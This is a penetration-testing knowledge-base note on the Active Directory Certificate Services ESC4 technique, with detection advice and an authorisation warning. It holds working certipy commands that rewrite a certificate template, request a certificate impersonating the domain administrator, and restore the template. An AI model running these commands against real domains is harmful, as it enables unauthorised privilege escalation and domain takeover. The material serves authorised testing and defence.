---
note_id: AD-4C-14
title: "AD CS ESC4 (template ACL control)"
type: technique
phase: privesc
mitre: [T1649]
impact_tier: standard
state_modifying: true
tools: [certipy, certify]
canvas_node_id: a5f4502c0cbe
tags: [active-directory, technique, phase/privesc, mitre/T1649, state-modifying]
---

# AD CS ESC4 (template ACL control)

> [!warning] Operational Safety (State-Modifying)
> This technique modifies Active Directory state (ACLs, attributes, objects, or templates). Snapshot or record the original state before execution and restore it immediately after verification.

**MITRE:** `T1649`  |  **Phase:** `privesc`  |  **Tools:** `certipy`, `certify`
> **Detection:** Audit certificate-template owner, DACL, inherited rights and changes to security-sensitive template attributes.

---

### Affected object / attribute
**Certificate template object** — `nTSecurityDescriptor` (WriteOwner / WriteDacl / GenericAll).

### Concept (deep)
The attacker holds **write access on a template**, edits it to allow **SAN supply**, exploits it as ESC1, then **restores the original ACL**. This is a **state-changing** attack and must be authorised.

### Commands
```bash
# ── Modify template to enable SAN supply ────────────────────────────
certipy template -u lowpriv@corp.local -p 'Password123!' \
  -template VulnerableTemplate -save-old

# ── Exploit as ESC1 ──────────────────────────────────────────────────
certipy req -u lowpriv@corp.local -p 'Password123!' \
  -ca CORP-CA -template VulnerableTemplate \
  -upn administrator@corp.local

# ── Restore the original ACL ─────────────────────────────────────────
certipy template -u lowpriv@corp.local -p 'Password123!' \
  -template VulnerableTemplate -restore
```

### Detection
**5136** on `pKICertificateTemplate`; monitor template ACL changes and `msPKI-*` attribute edits.

---

## Connections
- **Parent MOC:** [[04c - AD CS Exploitation Pipeline]]
- **Downstream / Next Steps:** [[ADCS ESC1]] *(unlock SAN flag)*
- **Related Concepts:** [[ADCS ESC1]], [[AD CS ESC5 (PKI object permissions)]], [[AD CS ESC14 (explicit certificate mapping)]]
- **Tools Used:** [[Certipy]], [[Certify]]
- **Visual Map:** [[AD.canvas]]
